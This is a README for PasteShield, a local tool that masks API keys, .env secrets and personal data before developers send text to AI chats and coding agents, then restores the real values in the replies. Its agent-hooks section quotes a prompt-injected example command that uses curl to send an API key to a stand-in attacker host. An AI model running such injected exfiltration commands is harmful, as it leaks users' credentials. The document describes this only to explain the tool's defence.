<!-- mcp-name: io.github.963239327/pasteshield-secret-sanitizer -->
<div align="center">

<img src="./assets/icon.png" alt="PasteShield Logo" width="88" />

# PasteShield — Redact API Keys & .env Secrets for AI

**Redact API keys, `.env` secrets, JWTs, database URIs, cloud connection strings & internal IPs before prompting ChatGPT, Claude, Cursor, or Copilot, in your editor or on AI chat pages in Chrome, Edge and Firefox — and auto-unmask AI code replies (1 hotkey in VS Code: `Cmd+Alt+V`).**

[![Install on VS Code Marketplace](https://img.shields.io/badge/VS_Code_Marketplace-v1.2.31_Live-007ACC?style=for-the-badge&logo=visualstudiocode&logoColor=white)](https://marketplace.visualstudio.com/items?itemName=craftleaf-studio.pasteshield-ai-secret-sanitizer)
[![Add to Chrome](https://img.shields.io/badge/Add_to_Chrome-For_AI_chat_pages-4285F4?style=for-the-badge&logo=googlechrome&logoColor=white)](https://chromewebstore.google.com/detail/ijnbemfmajeojenchanlfcjkgoaidnde?utm_source=github&utm_medium=readme)
[![Install on Open VSX (Cursor / Windsurf / VSCodium)](https://img.shields.io/badge/Open_VSX_Verified-v1.2.31_Live-a60ee5?style=for-the-badge&logo=eclipseide&logoColor=white)](https://open-vsx.org/extension/craftleaf-studio/pasteshield-ai-secret-sanitizer)
[![Live Browser Playground](https://img.shields.io/badge/Try_Live_Playground-100%25_In_Browser-06b6d4?style=for-the-badge&logo=html5&logoColor=white)](https://963239327.github.io/craftleaf-studio/extensions/pasteshield/)
[![Unlock PasteShield Pro / Team](https://img.shields.io/badge/PasteShield_Pro_%2F_Team-%249_Solo_%7C_%2429_Team-f59e0b?style=for-the-badge)](https://stardustdemo.gumroad.com/l/pasteshield-pro)

[![Official MCP Registry](https://img.shields.io/badge/MCP_Registry-v1.2.31_Active-8b5cf6)](https://registry.modelcontextprotocol.io/v0.1/servers?search=pasteshield)
[![Glama MCP Score](https://glama.ai/mcp/servers/963239327/pasteshield-secret-sanitizer/badges/score.svg)](https://glama.ai/mcp/servers/963239327/pasteshield-secret-sanitizer)
![Zero Dependencies](https://img.shields.io/badge/dependencies-0-success)
![100% Local Vault](https://img.shields.io/badge/secret_vault-100%25_local-blue)
![Node & Bun Ready](https://img.shields.io/badge/CLI_%26_MCP-Node.js_%26_Bun-339933)
![License MIT](https://img.shields.io/badge/license-MIT-brightgreen)

[**VS Code Marketplace →**](https://marketplace.visualstudio.com/items?itemName=craftleaf-studio.pasteshield-ai-secret-sanitizer) · [**Open VSX (Cursor / VSCodium) →**](https://open-vsx.org/extension/craftleaf-studio/pasteshield-ai-secret-sanitizer) · [**Chrome add-on (AI chat pages) →**](https://chromewebstore.google.com/detail/ijnbemfmajeojenchanlfcjkgoaidnde?utm_source=github&utm_medium=readme) · [**Edge add-on →**](https://microsoftedge.microsoft.com/addons/detail/ffeejigoapcghpmgmenjmkgomhljignc) · [**Firefox add-on →**](https://addons.mozilla.org/en-US/firefox/addon/pasteshield/) · [**Live Playground →**](https://963239327.github.io/craftleaf-studio/extensions/pasteshield/) · [**CLI & MCP ↓**](#4-ways-to-use-pasteshield) · [**Agent hooks ↓**](#protect-ai-coding-agents-claude-code--cursor--codex--opencode) · [**PasteShield Pro ($9) ↓**](#free-vs-pasteshield-pro-comparison)

<img src="./assets/editor-demo.gif" alt="PasteShield in VS Code: Copy Sanitized turns the fake keys of a .env into placeholders such as OPENAI_KEY_1 for the AI, then Restore puts the real values back into the answer" width="900" />

</div>

---

## Why Developers Use PasteShield Instead of `***REDACTED***`

Every day, developers paste `.env` configs, Kubernetes manifests, crash logs, and `curl` traces into ChatGPT, Claude, DeepSeek, or Cursor. Manually replacing values with `***REDACTED***` breaks two things:
1. **LLMs lose cross-variable identity** (the model cannot tell if two `***` strings are the same database host or two different tokens).
2. **Pasting the AI's refactored code back breaks your app** until you manually hunt down and re-insert every secret.

**PasteShield solves both in `<1ms` with zero cloud calls:**
- Maps each unique secret to a **deterministic semantic token** (`<OPENAI_KEY_1>`, `<DB_URI_1>`, `<GITHUB_TOKEN_1>`, `<INTERNAL_IP_1>`).
- Identical secrets across multiple lines or files always map to the **exact same placeholder** so the LLM preserves variable relationships.
- **Restores your exact original secrets in 1 click** (`Cmd+Alt+R` in VS Code / Cursor, or `pasteshield restore` in CLI) when you paste the AI's solution back.

<p align="center">
  <img src="./assets/screenshot_1_before_after.png" alt="PasteShield Before and After Reversible AI Secret Sanitization in VS Code and Cursor" width="900" />
</p>

---

## Before & After Roundtrip Example

### 1. Raw Local Snippet (Stays on Your Machine)
```dotenv
# Production Checkout Service (.env)
OPENAI_API_KEY=sk-proj-EXAMPLE000000000000000000000001
GITHUB_DEPLOY_TOKEN=ghp_EXAMPLE00000000000000000000000001
DATABASE_URL="postgresql://svc_orders:Pr0dP4ss!@10.24.8.15:5432/orders_db"
ONCALL_EMAIL=secops@acme-fintech.example
```

### 2. Sanitized Prompt Sent to ChatGPT / Claude / Cursor (`Cmd+Alt+C`)
```dotenv
# Production Checkout Service (.env)
OPENAI_API_KEY=<OPENAI_KEY_1>
GITHUB_DEPLOY_TOKEN=<GITHUB_TOKEN_1>
DATABASE_URL="<DB_URI_1>"
ONCALL_EMAIL=<EMAIL_1>
```

### 3. AI Generates Refactored Code -> 1-Click Local Restore (`Cmd+Alt+R`)
```ts
// AI outputs placeholders -> PasteShield restores real credentials locally in <1ms:
export const checkoutEnv = {
  openAiKey: "sk-proj-EXAMPLE000000000000000000000001",
  databaseUrl: "postgresql://svc_orders:Pr0dP4ss!@10.24.8.15:5432/orders_db",
  deployToken: "ghp_EXAMPLE00000000000000000000000001",
  alertEmail: "secops@acme-fintech.example",
};
```

<img src="./assets/editor-restore-reply.png" alt="PasteShield in VS Code: an AI reply that uses placeholders such as OPENAI_KEY_1 on the left and, on the right, the same reply after Restore with the real values back" width="900" />

---

## Protect AI Coding Agents (Claude Code · Cursor · Codex · OpenCode)

Agents read `.env` files, logs and configs on their own: nothing is pasted, so no editor command sees it. `pasteshield hook` runs inside the agent's own hooks in Claude Code, Cursor, GitHub Copilot CLI, Gemini CLI, OpenAI Codex CLI and OpenCode:

```bash
npm install -g pasteshield            # recommended: hooks run on every tool call, and a global install starts fastest
pasteshield hook install --claude     # ~/.claude/settings.json  (--project: .claude/settings.json)
pasteshield hook install --cursor     # ~/.cursor/hooks.json     (--project: .cursor/hooks.json)
pasteshield hook install --copilot    # ~/.copilot/hooks/pasteshield.json  (--project: .github/hooks/pasteshield.json)
pasteshield hook install --gemini     # ~/.gemini/settings.json  (--project: .gemini/settings.json)
pasteshield hook install --codex      # ~/.codex/hooks.json ($CODEX_HOME)  (--project: .codex/hooks.json); then trust them in Codex's /hooks
pasteshield hook install --opencode   # ~/.config/opencode/plugins/pasteshield.js  (--project: .opencode/plugins/); then restart OpenCode
pasteshield hook uninstall --claude   # removes only PasteShield's entries
```

**Claude Code plugin** (no npm install; needs Node.js on your `PATH`): run `/plugin marketplace add 963239327/pasteshield-secret-sanitizer`, then `/plugin install pasteshield@pasteshield`. It adds the same Claude Code hooks; use either the plugin or `hook install --claude`, not both.

**Codex plugin**: run `codex plugin marketplace add 963239327/pasteshield-secret-sanitizer`, then `codex plugin add pasteshield@pasteshield`. It adds the same hooks as `hook install --codex` plus the MCP server; trust them in `/hooks`, and use either the plugin or `hook install --codex`, not both.

**GitHub Copilot CLI plugin** (needs Node.js on your `PATH`): `copilot plugin install 963239327/pasteshield-secret-sanitizer` adds the MCP server and the same Copilot CLI hooks (`com.github.copilot/hooks/hooks.json`), run from the plugin's own copy of PasteShield; use either the plugin or `hook install --copilot`, not both.

**Cursor plugin** (`.cursor-plugin/` in this repository): the same Cursor hooks plus the MCP server, run from the plugin's own copy of PasteShield; use either the plugin or `hook install --cursor`, not both.

- **Claude Code masks what the agent reads**: the output of Read, Bash, Grep, WebFetch, file edits and MCP tools reaches the model with placeholders (`<OPENAI_KEY_1>`), and a secret keeps its placeholder for the whole session.
- **Claude Code restores what the agent writes**: Edit, MultiEdit, Write and NotebookEdit calls get the real values back before they run, so files on disk keep your real secrets and nothing interrupts you. Shell commands are not restored, so a prompt-injected `curl https://attacker.example/?k=<API_KEY_1>` never gets the real key; opt in with `--restore-shell`.
- **Prompts with secrets are stopped** (Claude Code and Cursor) with a masked copy to send instead; in Claude Code, edits that use its placeholders get the real values back. Claude Code sends a file you reference with `@` without a tool call, so no tool hook sees it: PasteShield checks every `@` file (up to 256 KB) at submit and stops the prompt if one holds secrets, naming the file and the kinds of secret, never the values. Ask Claude to read the file instead, or set `CLAUDE_CODE_DISABLE_FILE_MENTIONS=1` in your user settings (Claude Code 2.1.299+) so `@` files always go through the masked Read tool.
- **Cursor denies the agent's reads of files with secrets**, naming the file and the kinds of secret, never the values (Cursor hooks cannot replace a built-in tool's output). Cursor also runs Claude Code's hooks; PasteShield's Claude entries step aside there, so nothing is blocked twice.
- **GitHub Copilot CLI**: tool results (view, bash, grep, web_fetch, MCP) reach the model with placeholders, create/edit/apply_patch get the real values back, and the prompt the model receives is masked before it leaves your machine. Shell commands are restored only with `--restore-shell`.
- **Gemini CLI**: the output of read_file, run_shell_command, grep, glob, web_fetch, MCP tools and the file writes that echo their content is replaced by its masked copy (you see a "PasteShield masked …" line), write_file and replace get the real values back, and prompts with secrets are stopped with a masked copy. Files and folders you reference with `@` are checked too, because Gemini CLI sends them without a tool call: a prompt whose `@` files hold secrets is stopped, naming the files, never the values. The Gemini extension ships these hooks (`hooks/hooks.json`), so installing it is enough.
- **OpenAI Codex CLI**: the output of shell commands, `apply_patch` and MCP tools is replaced by its masked copy (you see a "PasteShield masked …" line), `apply_patch` gets the real values back before it writes, and prompts with secrets are stopped with a masked copy. Codex runs new or changed hooks only after you trust them: open `/hooks` in Codex once after installing. Shell commands are restored only with `--restore-shell`; hosted tools such as web search do not pass through hooks.
- **OpenCode**: a plugin rather than a hook command, so it runs inside OpenCode with no process per call. Prompts are masked before OpenCode stores them, every tool's output is masked, `write`, `edit` and `patch` get the real values back, and the history sent to the model is masked again. Shell commands are restored only with `--restore-shell`. Run the install command again after updating PasteShield: the plugin file is a copy.
- **Local and temporary**: the session's placeholder map lives in `~/.pasteshield/agent/<session>.json` (owner-only) and is deleted when the agent session ends; maps older than 7 days are removed. Your `.pasteshield.json` settings for emails, private IPs and entropy apply.
- **Safe to rerun**: install merges into your settings and keeps your other hooks. `--project` pins the installing release (`npx --yes pasteshield@<version>`) so the whole team runs the same one; a user-level install uses the global `pasteshield` when it is on your `PATH`. A `--project` install also adds PasteShield to `.vscode/extensions.json`, so VS Code offers your teammates the editor extension (`--no-editor-recommendation` skips it; a file with comments is left as it is).

---

## Mask Secrets Pasted into AI Chat Pages (Browser Extension)

[**Install from the Chrome Web Store →**](https://chromewebstore.google.com/detail/ijnbemfmajeojenchanlfcjkgoaidnde?utm_source=github&utm_medium=readme) · [**Install from Microsoft Edge Add-ons →**](https://microsoftedge.microsoft.com/addons/detail/ffeejigoapcghpmgmenjmkgomhljignc) · [**Install from Firefox Add-ons →**](https://addons.mozilla.org/en-US/firefox/addon/pasteshield/)

**Without a store (offline or managed machines):** download [`pasteshield-browser-extension-chromium.zip`](https://github.com/963239327/pasteshield-secret-sanitizer/releases/latest/download/pasteshield-browser-extension-chromium.zip) (the same package the browser stores get) and unzip it; open `chrome://extensions`, turn on **Developer mode**; click **Load unpacked** and pick the unzipped folder.

Paste code, logs or a `.env` file into ChatGPT, Claude, Gemini, Microsoft Copilot, Perplexity, DeepSeek, Grok or Mistral Le Chat in the browser: PasteShield masks the keys, tokens and passwords before the page sees them (`<OPENAI_KEY_1>`), shows what it masked with a one-click **Paste original**, and draws the real values over the placeholders in the reply on your screen only. A key typed by hand is masked when you press Enter or click Send. The page keeps the placeholder and nothing is typed back into it. The placeholder list lives in the tab's memory, with no telemetry; the same Pro key adds your company domains and custom patterns, and your own AI sites (a company AI portal or self-hosted chat). Teams can force-install it with their settings and licence key locked through Chrome, Edge or Firefox enterprise policy: [roll out to your team](browser-extension/README.md#roll-out-to-your-team-managed-policy). Details: [`browser-extension/`](browser-extension/).

---

## 4 Ways to Use PasteShield

### Local MCP Server (Claude Desktop · Cursor · Windsurf · VS Code Copilot)
Run PasteShield as a **zero-dependency local stdio MCP Server** (`sanitize_snippet`, `restore_snippet`, `audit_workspace_secrets`) with zero npm signup required.

**One-click install:** [Claude Desktop (`.mcpb`)](https://github.com/963239327/pasteshield-secret-sanitizer/releases/latest/download/pasteshield-secret-sanitizer.mcpb) — download, then double-click to install (no Node or git needed) · [VS Code](https://vscode.dev/redirect?url=vscode%3Amcp%2Finstall%3F%257B%2522name%2522%253A%2522pasteshield%2522%252C%2522command%2522%253A%2522npx%2522%252C%2522args%2522%253A%255B%2522-y%2522%252C%2522pasteshield%2522%252C%2522--mcp%2522%255D%257D) · [Cursor](https://cursor.com/install-mcp?name=pasteshield&config=eyJjb21tYW5kIjoibnB4IiwiYXJncyI6WyIteSIsInBhc3Rlc2hpZWxkIiwiLS1tY3AiXX0=)

**Gemini CLI:** `gemini extensions install https://github.com/963239327/pasteshield-secret-sanitizer` adds the MCP server, the agent hooks above (masks what the agent reads, restores what it writes) and a short `GEMINI.md` that tells Gemini when to call the server.

**Other clients** (Windsurf, Cline, Claude Code…): add this to the client's MCP config file and restart it. VS Code and Cursor links run the same command, which needs Node.js.

```json
{
  "mcpServers": {
    "pasteshield": {
      "command": "npx",
      "args": ["-y", "pasteshield", "--mcp"]
    }
  }
}
```
`restore_snippet` takes `text` and an `outputPath` and writes the restored code to that file inside the workspace root (the server's working directory, or `PASTESHIELD_WORKSPACE_ROOT`; in the Copilot CLI plugin, the session's folder). Its result only reports the file and the placeholder count: real secret values never go back to the model, and paths outside the root are refused. Placeholder numbers start at a random six digits in each server process (`<OPENAI_KEY_482130>`), so a placeholder from before a restart is listed in `unresolvedPlaceholders` and never gets another secret's value.

`audit_workspace_secrets` lists where secrets sit in the workspace, including gitignored and never-committed files such as `.env` that commit and push scanners (GitHub secret scanning, session-end hooks) never see, with masked previews only, so the agent knows which files hold secrets without reading them. It reads only inside the same root: `targetPath` (relative or absolute) must lie under it, symlinks that lead outside are skipped, and unreadable files or folders are counted in `skipped` instead of failing the audit. In a folder it reads files up to 2 MB, 1,000 at most, and lists what that leaves out in `notRead`; a file named as `targetPath` is read whatever its size.

Also installable in 1 click from the [**Official Visual Studio Marketplace**](https://marketplace.visualstudio.com/items?itemName=craftleaf-studio.pasteshield-ai-secret-sanitizer) and [**Verified Open VSX Registry (Cursor / Windsurf / VSCodium)**](https://open-vsx.org/extension/craftleaf-studio/pasteshield-ai-secret-sanitizer).

### Option A: VS Code, Cursor, Windsurf & VSCodium Extension
1. Install from the [**VS Code Marketplace**](https://marketplace.visualstudio.com/items?itemName=craftleaf-studio.pasteshield-ai-secret-sanitizer) (VS Code) or [**Open VSX Registry (`verified` publisher `craftleaf-studio`)**](https://open-vsx.org/extension/craftleaf-studio/pasteshield-ai-secret-sanitizer) (Cursor, Windsurf, VSCodium). Store installs update themselves.
2. Or from a terminal: `code --install-extension craftleaf-studio.pasteshield-ai-secret-sanitizer` (`cursor`, `windsurf` and `codium` take the same ID).
3. Highlight any code/log and press:
   - **`Cmd+Alt+C`** (`Ctrl+Alt+C`) — **Copy Sanitized Selection for AI**
   - **`Cmd+Shift+Alt+V`** (`Ctrl+Shift+Alt+V`) — **Sanitize Clipboard for AI**: text you copied from a terminal, browser tab or log, no editor needed (VS Code 1.97+ also offers **Paste sanitized** in the editor's paste options)
   - **`Cmd+Alt+V`** (`Ctrl+Alt+V`) — **Paste & Auto-Unmask AI Reply at Cursor**
   - **`@pasteshield` in Copilot Chat** (VS Code 1.90+) — ask with your question and `#file` attachments sanitized; the reply streams back with real values restored (`/fix` for corrected code, `/scan` to list secrets masked without a model call)
   - **`Cmd+Alt+R`** (`Ctrl+Alt+R`) — **Restore Original Values from Clipboard / Selection**
   - **`PasteShield: Sanitize Current Editor`** (Command Palette or editor context menu) — **Sanitize the selection, or the whole file after a confirmation, in place**
   - **Hover any `<CATEGORY_N>` token** — View safe masked preview (`sk-p••••••••uv`; values under 16 characters show no characters at all) from the local vault
   - **Keep restores across reloads (optional)** — the vault lives in memory by default; turn on `pasteshield.persistVault` to also keep the mappings in your OS keychain (VS Code SecretStorage, per workspace, expiring after `pasteshield.persistVaultHours`, default 24)
   - **Team `.pasteshield.json` + Pre-Commit Gate** — Run `pasteshield init-policy --install-hook` to enforce repo-level redaction rules across your team. Company domains and custom rules need a Pro key on every machine that commits (`$PASTESHIELD_LICENSE`); without one the gate says which rules it skipped and stops the commit. The policy goes in the repository's top folder, where the hook reads it, even when you run the command from a subfolder. The hook runs the `pasteshield` CLI on your `PATH`, or else the release that installed it (pinned to its tag), it goes where Git runs hooks (husky's `.husky/pre-commit` or any `core.hooksPath`, from any subfolder or worktree), and it never replaces a pre-commit hook you already have: it prints the line to add instead. It also recommends the editor extension in `.vscode/extensions.json` (`--no-editor-recommendation` skips it) (`$29` 5-Seat Team Policy Pack / `$9` Solo Pro)

**Offline / air-gapped install:** download [`pasteshield-ai-secret-sanitizer-1.2.31.vsix`](https://github.com/963239327/pasteshield-secret-sanitizer/releases/download/v1.2.31/pasteshield-ai-secret-sanitizer-1.2.31.vsix) from [GitHub Releases](https://github.com/963239327/pasteshield-secret-sanitizer/releases/latest), then run **`Extensions: Install from VSIX...`** from the Command Palette (or `code --install-extension pasteshield-ai-secret-sanitizer-1.2.31.vsix`). A `.vsix` install does not update itself: install the next release the same way.

### Option B: Instant Zero-Install Browser Playground
Need to scrub a crash log or `.env` snippet right now without installing anything?
👉 **[Open Live PasteShield Browser Playground](https://963239327.github.io/craftleaf-studio/extensions/pasteshield/)** *(100% client-side JS, works offline after page load)*.

<img src="./assets/demo-sanitize-restore.png" alt="PasteShield in the browser playground: a .env file, the same text with placeholders such as OPENAI_KEY_1 for the AI, and the AI reply with the real values restored" width="900" />

### Option C: Quickstart CLI & JavaScript SDK (Node.js / Bun, 0 Dependencies)

```bash
git clone https://github.com/963239327/pasteshield-secret-sanitizer.git
cd pasteshield-secret-sanitizer

# Run interactive roundtrip demo in your terminal:
node bin/pasteshield-cli.js demo

# Sanitize clipboard on macOS before pasting into ChatGPT / Claude:
pbpaste | node bin/pasteshield-cli.js sanitize --vault .pasteshield-vault.json | pbcopy

# Restore real values into the AI's code reply on your clipboard:
pbpaste | node bin/pasteshield-cli.js restore --vault .pasteshield-vault.json | pbcopy

# Scan workspace or uncommitted `git diff` for accidental secret leaks:
node bin/pasteshield-cli.js scan --git-diff
```

In a folder, `scan` reads files up to 5 MB, 2,000 at most; a file you name is read whatever its size. UTF-16 files, such as the ones Windows PowerShell writes with `>`, are read like any other, and so are UTF-8 files it added UTF-16 lines to with `>>`. Anything it could not read is listed as `Not read`, and the status is then `INCOMPLETE` instead of `CLEAN` (exit code 1 when nothing could be read, 2 when secrets were found). A policy file that is not valid JSON, or a custom rule that is not a valid expression, is listed as `Rules not applied`; a scan without findings then ends with `INCOMPLETE` and exit code 1. The same goes for company domains and custom rules when no valid Pro key is set, so the pre-commit gate stops rather than pass on rules it did not run. It also stops when git cannot give it the staged diff, or when a staged text file could not be read.

Use `sanitizer-core.js` directly as a zero-dependency CommonJS or browser module:
```js
const PasteShieldCore = require('./sanitizer-core');

const vault = PasteShieldCore.createVault();
const { sanitizedText, totalRedactions } = vault.sanitize(process.env.RAW_LOG_SNIPPET || 'OPENAI_API_KEY=sk-proj-1234567890abcdefghijklm');
console.log(sanitizedText); // OPENAI_API_KEY=<OPENAI_KEY_1>

const { restoredText } = vault.restore(`export const key = "${sanitizedText.split('=')[1]}";`);
```

---

## 14 Built-In Secret & PII Detectors (Free Forever)

| Semantic Token | Detected Credentials & Formats |
| :--- | :--- |
| `<OPENAI_KEY_N>` | OpenAI (`sk-...`, `sk-proj-...`, `sk-svcacct-...`) & Anthropic (`sk-ant-...`) LLM keys |
| `<AWS_ACCESS_KEY_N>` | AWS IAM Access Key IDs (`AKIA...`, `ASIA...`, `ABIA...`, `ACCA...`) |
| `<GITHUB_TOKEN_N>` | GitHub Classic PATs (`ghp_`), OAuth/App (`gho_`, `ghu_`, `ghs_`, `ghr_`), Fine-Grained (`github_pat_`) |
| `<BEARER_JWT_N>` | 3-part signed JWTs (`eyJ...`) & HTTP `Authorization: Bearer <token>` headers |
| `<AZURE_CONN_STR_N>` | Azure Storage, Service Bus, Cosmos DB, IoT Hub & Azure SQL connection strings |
| `<DB_URI_N>` | PostgreSQL, MySQL, MariaDB, MongoDB, Redis, AMQP & ClickHouse URIs with embedded credentials (also `redis://:password@host`) |
| `<URL_PASSWORD_N>` | The password in any other URL (`https://user:password@host`, git, FTP, proxies); the user and host stay readable |
| `<HTTP_AUTH_N>` | HTTP credentials under any `Authorization` scheme (`Basic …`, `token …`, `SSWS …`, `Bot …`, `key=…`) & `curl -u user:password` passwords |
| `<CLI_PASSWORD_N>` | Passwords given on the command line (`mysql -pPASS`, `docker`/`podman`/`helm registry login -p`, `sshpass -p`, `mongosh -p`, `redis-cli -a`, `smbclient -U user%pass`, `az login -p`, `gh secret set --body`, `az keyvault secret set --value`, any command's `--password`/`--token`/`--api-key`/`--client-secret` flag, `sqlplus user/pass`, `chpasswd`), `.netrc` `password` entries & router and server configs (Cisco, Juniper, SNMP, RADIUS, `requirepass`, PPP secrets); `$VAR`, `--password-stdin` and port mappings stay |
| `<WEBHOOK_URL_N>` | Slack (`hooks.slack.com/services/…`, workflows, triggers), Discord, Microsoft Teams (`*.webhook.office.com`) & Google Chat webhook URLs; the host and path prefix stay readable |
| `<PRIVATE_KEY_BLOCK_N>` | Multi-line PEM, RSA, EC, OpenSSH & PGP `BEGIN ... PRIVATE KEY` blocks and PuTTY `.ppk` private lines |
| `<INTERNAL_IP_N>` | RFC1918 (`10.x`, `172.16-31.x`, `192.168.x`) & Tailscale/CGNAT (`100.64-127.x`) private IPv4s |
| `<EMAIL_N>` | Internal & customer email addresses |
| `<CARD_NUMBER_N>`, `<IBAN_N>`, `<SSN_N>` | Payment card numbers, IBANs and US Social Security numbers, each checked by its checksum or number ranges so order ids and timestamps stay readable; turn off with the `pasteshield.redactPersonalData` setting, `--no-personal-data` or `"redactPersonalData": false` in `.pasteshield.json` |
| `<PHONE_N>` | Phone numbers in `+44 20 7946 0958` or `(212) 555-0199` form; off by default, turn on with the `pasteshield.redactPhones` setting, `--phones` or `"redactPhones": true` in `.pasteshield.json` |
| `<ENV_SECRET_N>` | `.env` / YAML / JSON assignments (`*_SECRET`, `*_PASSWORD`, `*_PASS`, `*_TOKEN`, `*_API_KEY`, `passphrase`), XML config (`<password>…</password>`, `<add key="ApiKey" value="…"/>`), passwords written in prose (`the password is …`, `Password for root is: …`, `use password …`), login pairs (`login: admin / …`), passwords passed by position (`auth=("user", "…")`), session cookies, stored password hashes (`/etc/shadow`, `.htpasswd`, bcrypt, argon2), multipart form fields, registry credentials (`.npmrc` `//host/:_authToken=` / `_auth=` / `_password=`, Yarn `npmAuthIdent`, Composer `auth.json`), secret variables set without `=` (fish `set -gx`, `setenv`, `setx`, `aws configure set`, `setProperty`/`Setenv("…", "…")`), `kubectl --from-literal=password=`, connection-string `Password=`, `X-API-Key:` headers and `?api_key=` / `&sig=` URL parameters + standalone tokens from Stripe, Slack, Google API, SendGrid, npm, PyPI, GitLab, Hugging Face, Groq, xAI, Replicate, Perplexity, Shopify, DigitalOcean, Linear, Notion, Supabase, Doppler, Sentry (tokens & DSNs), Twilio, Telegram, Discord, Mailgun, Atlassian, Databricks, Postman, Google OAuth, HashiCorp Vault, Terraform Cloud, Pulumi, Docker Hub, Fly.io, Heroku, Netlify, Azure client secrets, Amazon Bedrock, PlanetScale, Vercel Blob, Buildkite, CircleCI, RubyGems, Snyk, Grafana, New Relic, Dynatrace, PostHog, NVIDIA, Tavily, LangSmith, Firecrawl, ElevenLabs, Square, Facebook, Airtable, Asana, Figma, Contentful, Resend, Mapbox, 1Password & age + **random-looking keys with no known prefix** (20+ characters in a quoted string or after `name=` / `name:` / a header; hashes, digests, UUIDs, lockfile lines and identifiers stay readable; turn off with the `pasteshield.entropyDetection` setting, `--no-entropy` or `"entropy": false` in `.pasteshield.json`) |

---

## Free vs. PasteShield Pro Comparison

<p align="center">
  <img src="./assets/screenshot_2_context_pack.png" alt="PasteShield Pro Multi-File Sanitized AI Markdown Context Pack and Git Diff Audit" width="900" />
</p>

| Feature | Free Community (`$0`) | PasteShield Pro (`$9` One-Time) | Studio All-Access (`$19` One-Time) |
| :--- | :---: | :---: | :---: |
| **14 Built-In Cloud, LLM, DB, JWT & PEM Detectors** | ✅ | ✅ | ✅ |
| **1-Click Reversible Session Vault (`Cmd+Alt+C` / `Cmd+Alt+R`)** | ✅ | ✅ | ✅ |
| **Zero-Dependency Node/Bun CLI & Browser Playground** | ✅ | ✅ | ✅ |
| **100% Offline Air-Gapped Execution (Zero Telemetry)** | ✅ | ✅ | ✅ |
| **Custom Corporate Domain Redaction (`*.corp.acme.internal` -> `<COMPANY_DOMAIN_1>`)** | — | ✅ | ✅ |
| **Custom Regex Rules (Jira/Linear IDs, Customer Keys, Proprietary Tokens)** | — | ✅ | ✅ |
| **Same Company-Domain & Custom Rules in the Browser Extension (AI chat pages)** | — | ✅ | ✅ |
| **Multi-File Sanitized AI Markdown Context Pack Exporter** | — | ✅ | ✅ |
| **Workspace & `git diff` Secret Leak Scan (extension: count + files · CLI `scan`: masked findings)** | ✅ | ✅ | ✅ |
| **Workspace & `git diff` Markdown Security Audit Report** | — | ✅ | ✅ |
| **Also Unlocks 4 Sister CraftLeaf Pro Tools** *(CleanPrint, IDPhoto 4×6, Invoice CRM, CardSheet Duplex)* | — | — | ✅ (Gumroad Master Key) |

👉 **[Get PasteShield Pro ($9 one-time · unlocked with a Gumroad license key)](https://963239327.github.io/craftleaf-studio/extensions/pasteshield/#pro)** · **[Get Studio All-Access Pass ($19 — Unlocks All 5 Tools)](https://963239327.github.io/craftleaf-studio/#all-access)**

---

## More Privacy-First Tools by CraftLeaf Studio

All CraftLeaf tools run **100% client-side in your browser or local IDE** with zero file uploads:
- 🖨️ **CleanPrint** — Save ChatGPT, Claude, Gemini and other AI chats as clean PDFs or Markdown, entirely in your browser: [Edge](https://microsoftedge.microsoft.com/addons/detail/niahhcohdbfbndndfabaffkojngfldag?utm_source=pasteshield&utm_medium=listing&utm_campaign=cross-promo-1) · [Firefox](https://addons.mozilla.org/firefox/addon/cleanprint-ai-chat-to-pdf/?utm_source=pasteshield&utm_medium=listing&utm_campaign=cross-promo-1)
- 🎞️ **RedacStep** — Record step-by-step guides and bug repros that blur secrets and personal data automatically before you share them: [Chrome](https://chromewebstore.google.com/detail/kekhhpfhpfeebkhojokobdgbkimhaodl?utm_source=pasteshield&utm_medium=listing&utm_campaign=cross-promo-1) · [Edge](https://microsoftedge.microsoft.com/addons/detail/eigafpcdhbokogadklgabhilfkhhjahp?utm_source=pasteshield&utm_medium=listing&utm_campaign=cross-promo-1)
- 🪪 **[Passport & Visa 4×6" ID Photo Sheet Maker](https://963239327.github.io/craftleaf-studio/tools/id-photo/)** — Biometric US/Schengen/UK/Canada/China visa photo cropper tiled onto a `$0.39` 4×6" print sheet.
- 🧾 **[No-Signup Freelancer Invoice PDF Studio](https://963239327.github.io/craftleaf-studio/tools/invoice/)** — Instant multi-currency client invoices with local CRM memory & payment QR codes.
- 🗂️ **[CardSheet Duplex Flashcard & PnP Print Studio](https://963239327.github.io/craftleaf-studio/cardsheet/)** — Millimeter-accurate front/back duplex offset calibration for flashcards and tabletop cards.
- 🎲 **[Play *Star Chef Showdown* Free in Browser](https://963239327.github.io/craftleaf-studio/play/)** — Original 2-player rondel + blackjack-heat Print-and-Play board game with solo AI opponent.

## Development

How PasteShield is listed and published (MCP registries, plugin marketplaces, npm trusted publishing) and the traps behind each step: [docs/DISTRIBUTION.md](docs/DISTRIBUTION.md).

Zero dependencies: the tests use Node's built-in test runner (Node 22+) and never touch the network (the Gumroad license API is faked).

```bash
npm test                # unit + end-to-end tests (CLI and MCP server)
npm run test:coverage   # line / branch / function coverage report
npm run check           # CI gate: tests pass and coverage stays at the floor in coverage.config.json (100 %)
```

The VS Code / Cursor extension lives in [`vscode-extension/`](vscode-extension/) and uses the root `sanitizer-core.js`; the build copies the core into the `.vsix`.

The browser extension for AI chat pages lives in [`browser-extension/`](browser-extension/) and ships the same unchanged `sanitizer-core.js`: `npm run pack:browser` builds and audits the Chromium and Firefox packages into `dist/`, and `npm run e2e:browser` loads the build in muted headless Chromium against local copies of each chat page (needs `npx playwright install chromium` once).

### Releasing

```bash
node scripts/release.mjs bump 1.2.3      # every version site, server.json SHA-256 and a CHANGELOG stub
# fill in vscode-extension/CHANGELOG.md, commit, push main, then:
git tag v1.2.3 && git push origin v1.2.3
```

The tag runs [`publish-extensions.yml`](.github/workflows/publish-extensions.yml): it checks that every version matches the tag, builds the `.vsix`, the `.mcpb` and `server.json` (`node scripts/release.mjs build`), creates the GitHub Release, publishes to the VS Code Marketplace (OIDC), Open VSX (`OVSX_PAT` secret) and the MCP registry (OIDC), then waits until all three serve the new version (`node scripts/store-versions.mjs`). Re-running it for a published version changes nothing. Once the repository variable `NPM_PUBLISH` is `true`, it also publishes the CLI and MCP server to npm as [`pasteshield`](https://www.npmjs.com/package/pasteshield) with provenance (only `bin/`, the core, README and LICENSE ship).

